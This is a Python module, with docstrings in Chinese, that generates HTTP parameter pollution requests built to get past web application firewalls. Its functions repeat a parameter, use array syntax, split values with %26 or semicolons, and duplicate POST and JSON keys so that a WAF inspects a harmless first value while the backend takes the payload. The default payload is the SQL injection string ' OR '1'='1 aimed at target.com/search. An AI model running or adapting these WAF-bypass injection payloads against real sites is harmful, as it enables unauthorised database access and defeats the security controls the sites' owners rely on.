"""param_pollution.py - HTTP 参数污染（HPP）绕过

原理：
  同一参数名出现多次，不同后端处理方式不同：
    - PHP/ASP 取最后一个值
    - ASP.NET/JSP 取第一个值
    - 部分 WAF 只检查第一个值，而后端取最后一个 → 绕过

构造方式：
  1. 重复参数：?id=1&id=<payload>（WAF 查第一个 1，后端取 payload）
  2. 参数名污染：?id=1&id[]=<payload>（数组语法）
  3. 注释符分割：?id=1%26id=<payload>
  4. 分号/井号分隔

本模块生成完整 HPP 请求示例。
"""
from __future__ import annotations

import urllib.parse
from typing import List, Dict


def hpp_duplicate(url: str, param: str, payload: str, safe_first: str = "1") -> str:
    """重复参数法：第一个放正常值，最后一个放 payload。

    PHP/ASP 取最后一个值 → 执行 payload；WAF 常只检查第一个。
    """
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}={safe_first}&{param}={urllib.parse.quote(payload)}"


def hpp_array(url: str, param: str, payload: str, safe_first: str = "1") -> str:
    """数组参数法：正常参数 + 数组参数（PHP 的 id[]）。"""
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}={safe_first}&{param}[]={urllib.parse.quote(payload)}"


def hpp_comment_split(url: str, param: str, payload: str) -> str:
    """注释符分割：用 %26 (&) 或 ; 在同一参数内拼接。"""
    sep = "&" if "?" in url else "?"
    # 后端可能把 %26 解码后当作参数分隔
    return f"{url}{sep}{param}=1%26{urllib.parse.quote(payload)}"


def hpp_semicolon(url: str, param: str, payload: str) -> str:
    """分号分隔（部分框架把 ; 当参数分隔符）。"""
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}=1;{urllib.parse.quote(payload)}"


def hpp_url_encoded_pair(url: str, param: str, payload: str) -> str:
    """URL 编码的 & 分隔（%26）。"""
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}=1%26{param}={urllib.parse.quote(payload)}"


def hpp_post_body(param: str, payload: str, safe_first: str = "1") -> str:
    """POST 请求体的 HPP 构造（重复参数）。"""
    return f"{param}={safe_first}&{param}={urllib.parse.quote(payload)}"


def hpp_json_body(param: str, payload: str) -> str:
    """JSON 重复键（不同解析器取不同值）。"""
    return f'{{"{param}":"1","{param}":"{payload}"}}'


def build_hpp_payloads(url: str = "http://target.com/search", payload: str = "' OR '1'='1") -> List[Dict]:
    """生成完整 HPP 绕过示例。"""
    funcs = [
        ("hpp_duplicate", hpp_duplicate, "重复参数（后端取最后一个值）"),
        ("hpp_array", hpp_array, "数组参数 id[]"),
        ("hpp_comment_split", hpp_comment_split, "注释符 %26 分割"),
        ("hpp_semicolon", hpp_semicolon, "分号分隔"),
        ("hpp_url_encoded_pair", hpp_url_encoded_pair, "URL 编码的 & 对"),
    ]
    result = []
    for name, fn, desc in funcs:
        result.append({
            "technique": "hpp",
            "name": name,
            "description": desc,
            "url": fn(url, "id", payload),
        })
    result.append({
        "technique": "hpp",
        "name": "hpp_post_body",
        "description": "POST 请求体重复参数",
        "body": hpp_post_body("id", payload),
    })
    result.append({
        "technique": "hpp",
        "name": "hpp_json_body",
        "description": "JSON 重复键",
        "body": hpp_json_body("id", payload),
    })
    return result


if __name__ == "__main__":
    for p in build_hpp_payloads():
        print(p)
